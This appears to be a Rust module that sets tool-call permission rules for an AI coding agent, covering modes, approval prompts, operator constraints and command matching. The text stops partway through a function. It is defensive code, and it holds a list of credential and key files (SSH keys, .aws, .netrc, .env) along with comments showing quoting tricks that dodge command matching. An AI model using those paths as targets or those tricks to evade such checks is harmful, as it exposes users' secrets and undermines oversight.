//! Tool-call permission rules for Prometheus.
//!
//! A tool describes what a call would touch as an [`Access`]; a [`Policy`] answers
//! [`Decision::Allow`], [`Decision::Ask`] or [`Decision::Deny`], with the reason in words the
//! model and the user can act on. When several paths are involved, deny wins over ask, and ask
//! over allow.
//!
//! Paths are compared after [`resolve`], which removes `..` and follows symlinks, so a link inside
//! the workspace that points outside it is treated as outside.
//!
//! Operator constraints ([`ConstraintRule`]) can make an answer stricter — asking or denying where
//! the mode would allow — but never more permissive.

pub mod allowlist;
pub mod lane;
pub mod scrub;

pub use allowlist::Allowlist;
pub use lane::{Lane, Lanes};

use std::fmt::Write as _;
use std::io;
use std::path::{Component, Path, PathBuf};
use std::sync::{Arc, Mutex, PoisonError, RwLock};

use prometheus_kernel::decision::{
    self as kernel, ConstraintEffect, Decision as KernelDecision, Mode as KernelMode, PathClass,
};

/// How much the agent may do without asking.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Mode {
    /// Reads only. Writes are denied; the sandboxed shell cannot write the workspace.
    ReadOnly,
    /// Writes inside the workspace; anything outside it needs approval.
    WorkspaceWrite,
    /// Everything is allowed. Use inside a container or VM.
    Unrestricted,
}

impl Mode {
    /// The mode in the words of `--permissions`.
    #[must_use]
    pub const fn name(self) -> &'static str {
        match self {
            Self::ReadOnly => "read-only",
            Self::WorkspaceWrite => "workspace-write",
            Self::Unrestricted => "unrestricted",
        }
    }
}

/// What a tool call would touch.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Access {
    /// Paths it reads, already [`resolve`]d.
    pub reads: Vec<PathBuf>,
    /// Paths it writes, creates or deletes, already [`resolve`]d.
    pub writes: Vec<PathBuf>,
    /// A shell command it runs.
    pub command: Option<String>,
    /// Something outside the workspace it acts on, such as an MCP server's tool.
    pub external: Option<External>,
}

/// An action outside the workspace and the shell, such as an MCP server's tool.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct External {
    /// What it is, for the approval prompt: `the github server's create_issue`.
    pub what: String,
    /// Whether it only reads, or its server is trusted to act without asking.
    pub safe: bool,
}

impl Access {
    /// Reads `path`.
    #[must_use]
    pub fn read(path: PathBuf) -> Self {
        Self {
            reads: vec![path],
            ..Self::default()
        }
    }

    /// Writes `path`.
    #[must_use]
    pub fn write(path: PathBuf) -> Self {
        Self {
            writes: vec![path],
            ..Self::default()
        }
    }

    /// Runs `command` in the shell.
    #[must_use]
    pub fn command(command: impl Into<String>) -> Self {
        Self {
            command: Some(command.into()),
            ..Self::default()
        }
    }

    /// Acts outside the workspace: `safe` when it only reads or is trusted.
    #[must_use]
    pub fn external(what: impl Into<String>, safe: bool) -> Self {
        Self {
            external: Some(External {
                what: what.into(),
                safe,
            }),
            ..Self::default()
        }
    }
}

/// The answer for one call.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Decision {
    /// Run it.
    Allow,
    /// Run it only if the user approves; the text says why approval is needed.
    Ask(String),
    /// Do not run it; the text says which rule forbids it.
    Deny(String),
}

/// What settled a [`Decision`]: the rule, mode or constraint behind it. Reported next to the
/// decision so a debugger can say why a call ran, asked or was refused; the text the model sees
/// does not change.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Via {
    /// Unrestricted mode: nothing was checked.
    Open,
    /// The mode, the workspace or the sandbox decided, with nothing stricter or looser applying.
    Bounds(Mode),
    /// A rule the operator allowed turned an ask into an allow.
    Allowed {
        /// What the rule allows, in words ([`Rule::label`]).
        rule: String,
        /// Whether it was allowed for good rather than for this session.
        saved: bool,
    },
    /// An operator constraint tightened or forbade the call.
    Constraint {
        /// The constraint's id, such as `C1`.
        id: String,
    },
    /// The command allowlist: the command is not on it, so it is asked about in any mode.
    Allowlist,
}

/// What an ask begins with when the command allowlist made it, so a front end can tell such an
/// ask from the mode's own: the bypass gate never answers it, and Jev may be asked instead.
pub const ALLOWLIST_REASON: &str = "not on the command allowlist";

/// A [`Decision`] and what settled it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Verdict {
    /// The answer.
    pub decision: Decision,
    /// What settled it.
    pub via: Via,
}

const fn kernel_mode(mode: Mode) -> KernelMode {
    match mode {
        Mode::ReadOnly => KernelMode::ReadOnly,
        Mode::WorkspaceWrite => KernelMode::WorkspaceWrite,
        Mode::Unrestricted => KernelMode::Unrestricted,
    }
}

const fn kernel_decision(decision: &Decision) -> KernelDecision {
    match decision {
        Decision::Allow => KernelDecision::Allow,
        Decision::Ask(_) => KernelDecision::Ask,
        Decision::Deny(_) => KernelDecision::Deny,
    }
}

/// How firmly an operator stated a [`ConstraintRule`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Severity {
    /// Must hold: breaking it is a mistake the operator did not want to be asked about.
    Hard,
    /// Should hold: a call that looks like breaking it is worth a question.
    Soft,
}

/// What a call that breaks a [`ConstraintRule`] gets, at most.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ConstraintDecision {
    /// [`Decision::Deny`] it.
    Deny,
    /// [`Decision::Ask`] the user.
    Ask,
}

/// A constraint the operator stated in their instructions, and how to check it.
///
/// A constraint can only tighten ([`Decision::Allow`] into [`Decision::Ask`] or
/// [`Decision::Deny`], [`Decision::Ask`] into [`Decision::Deny`]); it never loosens. It bears on
/// what a call writes and on the shell command it runs, never on what it reads.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ConstraintRule {
    /// Stable id for the instruction, such as `C1`, used in the reason.
    pub id: String,
    /// The constraint in the operator's words, such as `Do not modify package-lock.json.`.
    pub text: String,
    /// How firmly it was stated.
    pub severity: Severity,
    /// What a call breaking it gets.
    pub decision: ConstraintDecision,
    /// Glob patterns matched against each written path and its file name: `*` matches within one
    /// path segment, `**` any number of segments, and a pattern with no `/`, such as
    /// `package-lock.json`, matches a file name at any depth. Checks writes only, not reads.
    pub paths: Vec<String>,
    /// Shell command patterns, matched with [`command_matches`]: `git commit` matches
    /// `git commit -m x`, `git stash && git commit` and `git commit`, but not `git commits`.
    pub commands: Vec<String>,
}

/// Whether `constraint` matches one of `writes` or `command`: the part of `access` a constraint
/// bears on.
/// What `path` holds when it is a file whose change should be the operator's call even inside the
/// workspace: secrets and keys. A template such as `.env.example` holds none.
fn sensitive(path: &Path) -> Option<&'static str> {
    let name = path.file_name()?.to_str()?.to_ascii_lowercase();
    let template = [".example", ".sample", ".template", ".dist"]
        .iter()
        .any(|suffix| name.ends_with(suffix));
    if (name == ".env" || name.starts_with(".env.")) && !template {
        return Some("an environment file, which usually holds secrets");
    }
    let key_file = matches!(
        name.as_str(),
        "id_rsa" | "id_ed25519" | "id_ecdsa" | "id_dsa" | "authorized_keys" | "known_hosts"
    ) || [".pem", ".key", ".p12", ".pfx", ".kdbx"]
        .iter()
        .any(|suffix| name.ends_with(suffix));
    if key_file {
        return Some("a key or certificate");
    }
    if matches!(
        name.as_str(),
        ".netrc" | ".npmrc" | ".pypirc" | "credentials" | "credentials.json" | ".git-credentials"
    ) {
        return Some("a credentials file");
    }
    path.components()
        .any(|part| matches!(part.as_os_str().to_str(), Some(".ssh" | ".gnupg" | ".aws")))
        .then_some("a credentials directory")
}

/// Commands that write to the files named in their arguments.
const WRITERS: &[&str] = &[
    "tee", "rm", "mv", "cp", "touch", "truncate", "dd", "chmod", "chown", "install", "ln", "patch",
    "rsync", "sed", "perl", "awk", "shred", "unlink", "rename", "mkdir", "rmdir", "git",
];

/// Whether `command` looks like it writes a file `pattern` names: a redirection or one of the
/// [`WRITERS`] along with a word that is such a path. The shell is not parsed, so this is a
/// guess, and it leans towards matching: an extra approval is cheaper than a constrained file
/// changed without one. What it cannot see (`npm install` rewriting `package-lock.json`, a script
/// that writes it) is left to the sandbox and the constraint's own wording.
fn command_writes_path(pattern: &str, command: &str, workspace: &Path) -> bool {
    let redirects = command.contains('>');
    let spaced: String = command
        .chars()
        .map(|c| {
            if matches!(
                c,
                ';' | '&' | '|' | '(' | ')' | '`' | '{' | '}' | '<' | '>' | '$' | '"' | '\'' | '\\'
            ) {
                ' '
            } else {
                c
            }
        })
        .collect();
    let words: Vec<&str> = spaced.split_whitespace().collect();
    let writes = redirects
        || words
            .iter()
            .any(|word| WRITERS.contains(&word.rsplit('/').next().unwrap_or(word)));
    if !writes {
        return false;
    }
    words.iter().any(|word| {
        // `of=file` (dd), `--output=file` and the like name a path after the `=`.
        let word = word.rsplit_once('=').map_or(*word, |(_, path)| path);
        if word.is_empty() || word.starts_with('-') {
            return false;
        }
        let path = if word.starts_with('/') {
            PathBuf::from(word)
        } else {
            workspace.join(word)
        };
        matches(pattern, &path)
            || path
                .strip_prefix(workspace)
                .is_ok_and(|inside| matches(pattern, inside))
    })
}

fn constraint_matches(constraint: &ConstraintRule, access: &Access, workspace: &Path) -> bool {
    let writes = access.writes.iter().any(|path| {
        // A relative pattern (`docs/**`, `src/*.rs`) is relative to the workspace, as the
        // operator wrote it; the paths here are absolute. Both forms are tried, so it matches.
        let relative = path.strip_prefix(workspace).ok();
        constraint.paths.iter().any(|pattern| {
            matches(pattern, path) || relative.is_some_and(|inside| matches(pattern, inside))
        })
    });
    let command = access.command.as_deref().is_some_and(|command| {
        constraint
            .commands
            .iter()
            .any(|pattern| command_matches(pattern, command))
    });
    // A path constraint holds for what the shell writes too, as far as the command shows it.
    let shell_writes = access.command.as_deref().is_some_and(|command| {
        constraint
            .paths
            .iter()
            .any(|pattern| command_writes_path(pattern, command, workspace))
    });
    writes || command || shell_writes
}

/// Whether the glob `pattern` matches `path`, split into `/`-separated segments.
///
/// `*` matches any run of characters within one segment and `**` any number of segments. A
/// pattern without `/` also matches the bare file name, so `package-lock.json` matches
/// `/ws/package-lock.json` and `/ws/sub/package-lock.json`. Matching leans towards matching, since
/// an extra approval is cheaper than a missed constraint.
#[must_use]
pub fn matches(pattern: &str, path: &Path) -> bool {
    if pattern.is_empty() {
        return false;
    }
    let pattern_segments: Vec<&str> = pattern.split('/').collect();
    let full = path.to_string_lossy();
    glob_segments(&pattern_segments, &full.split('/').collect::<Vec<_>>())
        || path.file_name().is_some_and(|name| {
            let name = name.to_string_lossy();
            glob_segments(&pattern_segments, &[&*name])
        })
}

/// Whether `pattern` segments match all of `path` segments.
fn glob_segments(pattern: &[&str], path: &[&str]) -> bool {
    let Some((head, rest)) = pattern.split_first() else {
        return path.is_empty();
    };
    if *head == "**" {
        // `**` may stand for no segment at all, or for one and then more.
        return glob_segments(rest, path)
            || (!path.is_empty() && glob_segments(pattern, &path[1..]));
    }
    let Some((first, tail)) = path.split_first() else {
        return false;
    };
    glob_segment(head, first) && glob_segments(rest, tail)
}

/// Whether `pattern` matches all of one segment, with `*` standing for any run of characters.
fn glob_segment(pattern: &str, segment: &str) -> bool {
    match pattern.split_once('*') {
        None => pattern == segment,
        Some((before, after)) => {
            let Some(rest) = segment.strip_prefix(before) else {
                return false;
            };
            (0..=rest.len())
                .filter(|end| rest.is_char_boundary(*end))
                .any(|end| glob_segment(after, &rest[end..]))
        }
    }
}

/// Whether `pattern` matches a run of whole words in `command`.
///
/// `pattern`, itself possibly several words, matches when `command`, trimmed, is it or starts with
/// it and a space, or when it appears anywhere as a whole sequence of words: `git commit` matches
/// `git commit -m x`, `cd /tmp && git commit` and `git commit`, but not `git commits` or
/// `legit commit`. Any run of whitespace separates words. Matching is biased towards matching:
/// when in doubt the call asks, since the worst case is one more approval, while a missed
/// constraint would run unchecked.
#[must_use]
pub fn command_matches(pattern: &str, command: &str) -> bool {
    let words: Vec<&str> = pattern.split_whitespace().collect();
    if words.is_empty() {
        return false;
    }
    let command = command.trim();
    let prefix = pattern.trim();
    if command == prefix
        || command
            .strip_prefix(prefix)
            .is_some_and(|rest| rest.starts_with(char::is_whitespace))
    {
        return true;
    }
    // The shell reads `true;git commit`, `echo $(git commit)` and `(git push)` as commands too,
    // though no whitespace separates their words from the operators around them. Quotes and
    // backslashes are read two ways: as separators (`echo 'git commit'`), and as nothing at all,
    // as the shell does (`git co''mmit`, `g\it commit`, `"git" commit`).
    let operators = |c: char| {
        matches!(
            c,
            ';' | '&' | '|' | '(' | ')' | '`' | '{' | '}' | '<' | '>' | '$'
        )
    };
    let separated: String = command
        .chars()
        .map(|c| {
            if operators(c) || matches!(c, '"' | '\'') {
                ' '
            } else {
                c
            }
        })
        .collect();
    let joined: String = command
        .chars()
        .filter(|c| !matches!(c, '"' | '\'' | '\\'))
        .map(|c| if operators(c) { ' ' } else { c })
        .collect();
    [separated, joined].iter().any(|text| {
        let tokens: Vec<&str> = text.split_whitespace().collect();
        // `/usr/bin/git`, `./git` and `git` are one program.
        let basenames: Vec<&str> = tokens
            .iter()
            .map(|token| token.rsplit('/').next().unwrap_or(token))
            .collect();
        let stripped = without_git_options(&basenames);
        [tokens, basenames, stripped]
            .iter()
            .any(|tokens| tokens.windows(words.len()).any(|window| window == words))
    })
}

/// The words with the options `git` takes before its subcommand left out, so that
/// `git -C dir commit` and `git --no-pager -c k=v commit` read as `git commit`.
fn without_git_options<'a>(tokens: &[&'a str]) -> Vec<&'a str> {
    let mut out = Vec::with_capacity(tokens.len());
    let mut after_git = false;
    let mut skip_next = false;
    for &token in tokens {
        if std::mem::take(&mut skip_next) {
            continue;
        }
        if after_git && token.starts_with('-') {
            skip_next = matches!(
                token,
                "-C" | "-c" | "--git-dir" | "--work-tree" | "--namespace"
            );
            continue;
        }
        after_git = token == "git";
        out.push(token);
    }
    out
}

/// The rules the operator chose to allow for good, shared by every clone of a policy and, when
/// there is a file, kept there for the next session in this workspace.
#[derive(Debug, Default)]
struct Remembered {
    rules: Vec<Rule>,
    file: Option<PathBuf>,
}

/// The mode and sandbox a session runs in, shared by every clone of its policy so the operator
/// can change them mid-session, and every subagent sees the change.
#[derive(Debug, Clone, Copy)]
pub struct Bounds {
    /// How much the agent may do without asking.
    pub mode: Mode,
    /// Whether shell commands run inside the sandbox.
    pub shell_sandboxed: bool,
}

/// The operator's standing rules: constraints written as such, and the risk lanes, whose closed
/// lane is compiled into constraints of its own. Held behind one lock so that changing them is
/// one step: no call is decided with the new lanes and the old rules.
#[derive(Debug, Default)]
struct Standing {
    constraints: Vec<ConstraintRule>,
    lanes: Lanes,
    closed: Vec<ConstraintRule>,
}

/// Permission rules for one session.
#[derive(Debug, Clone)]
pub struct Policy {
    /// The mode and whether the shell is sandboxed, shared: a change reaches every clone.
    bounds: Arc<Mutex<Bounds>>,
    workspace: PathBuf,
    readable: Vec<PathBuf>,
    /// Roots outside the workspace the file tools may write without asking: the session's
    /// scratch directory, and nothing else by default.
    writable: Vec<PathBuf>,
    /// What the operator stands behind (constraints and lanes), shared: a change reaches every
    /// clone, so a subagent, a worktree's policy and a flow's unit see it at their next call.
    standing: Arc<RwLock<Standing>>,
    remembered: Arc<Mutex<Remembered>>,
    /// Rules the operator allowed for this session only, in the interface: shared by every clone,
    /// so a subagent's own policy answers them too, and so does one rooted at another checkout.
    session: Arc<Mutex<Vec<Rule>>>,
    /// Constraints of this policy alone, held on top of the shared ones: what an agent type
    /// forbids its subagents, which the main agent, and every other clone, is not held to.
    extra: Vec<ConstraintRule>,
    /// The shell commands that may run without asking, when the operator wrote a list: a command
    /// that is not on it is asked about in every mode, bypass included.
    allowlist: Option<Arc<Allowlist>>,
}

impl Policy {
    /// Rules for `workspace` in `mode`. `shell_sandboxed` says whether shell commands run inside
    /// the Landlock sandbox; without it, every command needs approval outside unrestricted mode.
    ///
    /// No operator constraints are set; see [`Policy::with_constraints`].
    ///
    /// # Errors
    ///
    /// Returns an error when `workspace` cannot be resolved, for example because it does not exist.
    pub fn new(mode: Mode, workspace: &Path, shell_sandboxed: bool) -> io::Result<Self> {
        Ok(Self {
            bounds: Arc::new(Mutex::new(Bounds {
                mode,
                shell_sandboxed,
            })),
            workspace: workspace.canonicalize()?,
            readable: Vec::new(),
            writable: Vec::new(),
            standing: Arc::default(),
            remembered: Arc::default(),
            session: Arc::default(),
            extra: Vec::new(),
            allowlist: None,
        })
    }

    /// Holds shell commands to `allowlist`: one that is not on it is asked about, whatever the
    /// mode, unless the operator allowed a rule that covers it. Constraints still apply on top.
    #[must_use]
    pub fn with_allowlist(mut self, allowlist: Allowlist) -> Self {
        self.allowlist = Some(Arc::new(allowlist));
        self
    }

    /// Keeps the rules the operator allows for good in `file`, and loads the ones already there.
    ///
    /// A rule is one line, its key and its label separated by a tab. A line that is not that is
    /// skipped, so a damaged file loses its bad lines and nothing else. A rule that was allowed
    /// for good still never overrides an operator constraint, and never a deny.
    #[must_use]
    pub fn with_remembered_file(self, file: PathBuf) -> Self {
        let rules = std::fs::read_to_string(&file)
            .unwrap_or_default()
            .lines()
            .filter_map(|line| {
                let (key, label) = line.split_once('\t')?;
                (!key.is_empty()).then(|| Rule {
                    key: key.to_owned(),
                    label: label.to_owned(),
                })
            })
            .collect();
        *self
            .remembered
            .lock()
            .unwrap_or_else(PoisonError::into_inner) = Remembered {
            rules,
            file: Some(file),
        };
        self
    }

    /// Allows calls under `rule` for good: from now on, and in later sessions in this workspace
    /// when there is a file for it.
    ///
    /// # Errors
    ///
    /// Returns why the rule could not be saved. It stays allowed for this session either way.
    #[expect(
        clippy::significant_drop_tightening,
        reason = "the file is written under the lock, so two saves cannot cross"
    )]
    pub fn remember(&self, rule: &Rule) -> Result<(), String> {
        if rule.key.contains(['\t', '\n']) || rule.label.contains(['\t', '\n']) {
            return Err(
                "its path has a tab or a newline, which the rules file cannot hold".to_owned(),
            );
        }
        let mut remembered = self
            .remembered
            .lock()
            .unwrap_or_else(PoisonError::into_inner);
        if remembered.rules.iter().any(|known| known.key == rule.key) {
            return Ok(());
        }
        remembered.rules.push(rule.clone());
        Self::save(&remembered)
    }

    /// The rules allowed for good, oldest first.
    #[must_use]
    pub fn remembered(&self) -> Vec<Rule> {
        self.remembered
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .rules
            .clone()
    }

    /// Allows calls under `rule` for the rest of this session, and for every subagent's policy
    /// with it, without keeping it for a later one. A rule that covers one already allowed adds
    /// nothing and is not kept twice.
    pub fn allow_for_session(&self, rule: Rule) {
        let mut session = self.session.lock().unwrap_or_else(PoisonError::into_inner);
        if session
            .iter()
            .any(|known| known.key == rule.key || known.covers(&rule))
        {
            return;
        }
        // A narrower rule that is now covered by the wider one is dropped: the list is what
        // `/permissions` shows, and one rule reading `reads under /srv` is the whole story.
        session.retain(|known| !rule.covers(known));
        session.push(rule);
    }

    /// The rules allowed for this session, oldest first.
    #[must_use]
    pub fn session_rules(&self) -> Vec<Rule> {
        self.session
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .clone()
    }

    /// Forgets every rule allowed for this session. Rules kept for the workspace stay.
    pub fn forget_session_rules(&self) {
        self.session
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .clear();
    }

    /// Forgets every rule allowed for good, and empties the file.
    ///
    /// # Errors
    ///
    /// Returns why the file could not be emptied. The rules are forgotten for this session either
    /// way.
    #[expect(
        clippy::significant_drop_tightening,
        reason = "the file is written under the lock, so two saves cannot cross"
    )]
    pub fn forget_remembered(&self) -> Result<(), String> {
        let mut remembered = self
            .remembered
            .lock()
            .unwrap_or_else(PoisonError::into_inner);
        remembered.rules.clear();
        Self::save(&remembered)
    }

    /// Forgets the one rule allowed for good under `key`, and rewrites the file without it.
    ///
    /// # Errors
    ///
    /// Returns why the file could not be rewritten. The rule is forgotten for this session either
    /// way.
    #[expect(
        clippy::significant_drop_tightening,
        reason = "the file is written under the lock, so two saves cannot cross"
    )]
    pub fn forget_remembered_rule(&self, key: &str) -> Result<(), String> {
        let mut remembered = self
            .remembered
            .lock()
            .unwrap_or_else(PoisonError::into_inner);
        remembered.rules.retain(|rule| rule.key != key);
        Self::save(&remembered)
    }

    /// Writes the rules beside their file and moves them into place, so a crash leaves the old
    /// file or the new one.
    fn save(remembered: &Remembered) -> Result<(), String> {
        let Some(file) = &remembered.file else {
            return Ok(());
        };
        let mut text = String::new();
        for rule in &remembered.rules {
            let _ = writeln!(text, "{}\t{}", rule.key, rule.label);
        }
        let mut temporary = file.as_os_str().to_owned();
        temporary.push(".tmp");
        let temporary = PathBuf::from(temporary);
        if let Some(dir) = file.parent() {
            std::fs::create_dir_all(dir).map_err(|error| error.to_string())?;
        }
        std::fs::write(&temporary, text)
            .and_then(|()| std::fs::rename(&temporary, file))
            .map_err(|error| format!("{}: {error}", file.display()))
    }

    /// Also allows reads beneath `root` without asking, such as the directory where large tool
    /// output is saved, or the session's scratch directory.
    pub fn allow_reads_under(&mut self, root: &Path) {
        self.readable.push(resolve(&self.workspace, root));
    }

    /// Also allows writes beneath `root` without asking, in workspace-write as in read-only: the
    /// session's scratch directory, where the model keeps notes and experiments. Nothing inside
    /// the workspace needs this, and nothing outside it else gets it.
    pub fn allow_writes_under(&mut self, root: &Path) {
        self.writable.push(resolve(&self.workspace, root));
    }

    /// Adds operator constraints, which can only tighten decisions: they may turn an allow into an
    /// ask or a deny, and an ask into a deny, but never the other way.
    #[must_use]
    pub fn with_constraints(self, constraints: Vec<ConstraintRule>) -> Self {
        self.set_constraints(constraints);
        self
    }

    /// Replaces the operator's constraints, for this policy and every clone of it, from the next
    /// call. The closed lane's own rules are not among them and stay.
    pub fn set_constraints(&self, constraints: Vec<ConstraintRule>) {
        self.standing_mut().constraints = constraints;
    }

    /// Installs the operator's risk lanes. The closed lane also becomes a hard constraint, so it
    /// denies a write to a closed path or a closed command for every agent that shares these rules,
    /// and no approval opens it.
    #[must_use]
    pub fn with_lanes(self, lanes: Lanes) -> Self {
        self.set_lanes(lanes);
        self
    }

    /// Replaces the risk lanes, for this policy and every clone of it, from the next call: the
    /// closed lane's rules are rebuilt in the same step, so a pattern added is denied at once and
    /// one removed is allowed again, with the operator's constraints as they were.
    pub fn set_lanes(&self, lanes: Lanes) {
        let mut standing = self.standing_mut();
        standing.closed = lanes.closed_rules();
        standing.lanes = lanes;
    }

    fn standing_mut(&self) -> std::sync::RwLockWriteGuard<'_, Standing> {
        self.standing
            .write()
            .unwrap_or_else(PoisonError::into_inner)
    }

    fn standing(&self) -> std::sync::RwLockReadGuard<'_, Standing> {
        self.standing.read().unwrap_or_else(PoisonError::into_inner)
    }

    /// The risk lanes these rules carry now; empty unless [`Policy::with_lanes`] set them.
    #[must_use]
    pub fn lanes(&self) -> Lanes {
        self.standing().lanes.clone()
    }

    /// The constraints the operator wrote, without the closed lane's.
    #[must_use]
    pub fn constraints(&self) -> Vec<ConstraintRule> {
        self.standing().constraints.clone()
    }

    /// Every constraint a call is held to: the operator's, then the closed lane's.
    #[must_use]
    pub fn effective_constraints(&self) -> Vec<ConstraintRule> {
        let standing = self.standing();
        standing
            .constraints
            .iter()
            .chain(&standing.closed)
            .chain(&self.extra)
            .cloned()
            .collect()
    }

    /// The roots outside the workspace the file tools may read without asking: the tool-output
    /// directory and the skills', as [`Policy::allow_reads_under`] added them.
    #[must_use]
    pub fn readable(&self) -> &[PathBuf] {
        &self.readable
    }

    /// The workspace root, resolved.
    #[must_use]
    pub fn workspace(&self) -> &Path {
        &self.workspace
    }

    /// The session's mode.
    #[must_use]
    pub fn mode(&self) -> Mode {
        self.bounds
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .mode
    }

    /// Whether shell commands run inside the sandbox.
    #[must_use]
    pub fn shell_sandboxed(&self) -> bool {
        self.bounds
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .shell_sandboxed
    }

    /// What the sandboxed shell is confined to, as these rules configure it, or `None` when the
    /// shell is not sandboxed or the mode is unrestricted. The sandbox itself refuses with a bare
    /// `EACCES` and reports nothing, so this is what a failed command can be read against, not
    /// proof of which rule refused it.
    #[must_use]
    pub fn confinement(&self) -> Option<String> {
        let bounds = self.bounds();
        if !bounds.shell_sandboxed || bounds.mode == Mode::Unrestricted {
            return None;
        }
        let mut writes = if bounds.mode == Mode::ReadOnly {
            "nothing".to_owned()
        } else {
            self.workspace.display().to_string()
        };
        for root in &self.writable {
            let _ = write!(writes, ", {}", root.display());
        }
        let mut text = format!(
            "{} mode: the shell may write {writes}; Unix sockets are refused unless the user allows them",
            bounds.mode.name()
        );
        if !self.readable.is_empty() {
            let roots: Vec<String> = self
                .readable
                .iter()
                .map(|root| root.display().to_string())
                .collect();
            let _ = write!(text, "; extra readable roots: {}", roots.join(", "));
        }
        Some(text)
    }

    /// The session's mode and whether its shell is sandboxed, now.
    #[must_use]
    pub fn bounds(&self) -> Bounds {
        *self.bounds.lock().unwrap_or_else(PoisonError::into_inner)
    }

    /// Switches the mode of this policy and every clone of it, from the next call.
    pub fn set_mode(&self, mode: Mode) {
        self.bounds
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .mode = mode;
    }

    /// Says whether the shell is sandboxed, for this policy and every clone of it.
    pub fn set_shell_sandboxed(&self, sandboxed: bool) {
        self.bounds
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .shell_sandboxed = sandboxed;
    }

    /// These rules for another workspace, such as a subagent's own checkout of the repository.
    /// The mode, the sandbox, the operator's constraints, the extra readable roots and what was
    /// allowed for good carry over; only the root of what counts as "inside" changes.
    ///
    /// # Errors
    ///
    /// Returns an error when `workspace` cannot be resolved, for example because it does not exist.
    pub fn rooted_at(&self, workspace: &Path) -> io::Result<Self> {
        Ok(Self {
            workspace: workspace.canonicalize()?,
            ..self.clone()
        })
    }

    /// These rules in read-only mode, as for a subagent that may look but not change. The mode
    /// is held here rather than shared, so a mode the operator switches mid-session does not
    /// widen a subagent that was made read-only.
    #[must_use]
    pub fn read_only(&self) -> Self {
        let bounds = self.bounds();
        Self {
            bounds: Arc::new(Mutex::new(Bounds {
                mode: Mode::ReadOnly,
                ..bounds
            })),
            ..self.clone()
        }
    }

    /// This policy with `rules` held on top of the shared constraints, for this copy only. A
    /// subagent whose agent type forbids a command or a path gets one: constraints only tighten,
    /// so it can only be made stricter than the main agent, never looser.
    #[must_use]
    pub fn restricted(&self, rules: Vec<ConstraintRule>) -> Self {
        let mut extra = self.extra.clone();
        extra.extend(rules);
        Self {
            extra,
            ..self.clone()
        }
    }

    /// Decides one call.
    ///
    /// The mode, the workspace and the sandbox decide first; then the operator constraints can
    /// make that answer stricter ([`ConstraintRule`]), never more permissive.
    ///
    /// A rule the operator allowed answers an ask, never a deny, and the constraints below still
    /// apply to what it lets through. A rule covers what lies beneath its directory, so allowing
    /// a read of one file allows the rest of that directory and its subdirectories.
    #[must_use]
    pub fn decide(&self, access: &Access) -> Decision {
        self.explain(access).decision
    }

    /// [`Self::decide`], with what settled the answer.
    #[must_use]
    pub fn explain(&self, access: &Access) -> Verdict {
        let mode = self.bounds().mode;
        let mut decision = self.decide_without_constraints(access);
        // A command off the list is an ask in every mode: this is the one check that bypass and
        // unrestricted do not skip. A deny and an ask already there keep their own reason.
        let off_list = matches!(decision, Decision::Allow)
            && self.allowlist.as_ref().is_some_and(|list| {
                access
                    .command
                    .as_ref()
                    .is_some_and(|command| !list.allows(command))
            });
        if kernel::apply_allowlist(kernel_decision(&decision), off_list) == KernelDecision::Ask
            && matches!(decision, Decision::Allow)
        {
            let command = access.command.as_deref().unwrap_or_default();
            decision = Decision::Ask(format!("{ALLOWLIST_REASON}: `{command}`"));
        }
        let allowed = if matches!(decision, Decision::Ask(_)) {
            self.allowed_by(access)
        } else {
            None
        };
        let ruled = allowed.is_some()
            && kernel::apply_approved_rule(kernel_decision(&decision), true)
                == KernelDecision::Allow;
        let (decision, via) = match allowed {
            Some((rule, saved)) if ruled => (Decision::Allow, Via::Allowed { rule, saved }),
            _ if off_list => (decision, Via::Allowlist),
            _ if mode == Mode::Unrestricted => (decision, Via::Open),
            _ => (decision, Via::Bounds(mode)),
        };
        let (decision, constraint) = self.tighten(access, decision);
        let via = constraint.map_or(via, |id| Via::Constraint { id });
        Verdict { decision, via }
    }

    /// The label of the one rule that covers `access` and was allowed, and whether it was
    /// allowed for good rather than for the session.
    fn allowed_by(&self, access: &Access) -> Option<(String, bool)> {
        let rule = self.rule(access)?;
        let saved = self
            .remembered
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .rules
            .iter()
            .any(|known| known.covers(&rule));
        if saved {
            return Some((rule.label, true));
        }
        self.session
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .iter()
            .any(|known| known.covers(&rule))
            .then_some((rule.label, false))
    }

    /// What the mode, the workspace and the sandbox say, before operator constraints.
    fn decide_without_constraints(&self, access: &Access) -> Decision {
        let bounds = self.bounds();
        if bounds.mode == Mode::Unrestricted {
            return Decision::Allow;
        }
        let mut ask = None;
        let mode = kernel_mode(bounds.mode);
        for path in &access.writes {
            // The session's scratch directory is the model's own, in every mode but a deny
            // that is not about where the write goes.
            let class = if self.writable.iter().any(|root| path.starts_with(root)) {
                PathClass::Scratch
            } else if !path.starts_with(&self.workspace) {
                PathClass::Outside
            } else if path.starts_with(self.workspace.join(".git")) {
                PathClass::Git
            } else if sensitive(path).is_some() {
                PathClass::Sensitive
            } else {
                PathClass::Inside
            };
            match kernel::write_decision(mode, class) {
                KernelDecision::Allow => {}
                KernelDecision::Deny => {
                    return Decision::Deny(format!(
                        "writing {} is not allowed: this session is read-only (--permissions read-only)",
                        path.display()
                    ));
                }
                KernelDecision::Ask => {
                    let reason = match class {
                        PathClass::Outside => format!(
                            "writing {} is outside the workspace {}",
                            path.display(),
                            self.workspace.display()
                        ),
                        PathClass::Git => {
                            format!("writing {} changes git's internal state", path.display())
                        }
                        PathClass::Sensitive => format!(
                            "writing {} changes {}",
                            path.display(),
                            sensitive(path).unwrap_or("a protected file")
                        ),
                        PathClass::Scratch | PathClass::Inside => {
                            format!("writing {} needs approval", path.display())
                        }
                    };
                    ask.get_or_insert(reason);
                }
            }
        }
        for path in &access.reads {
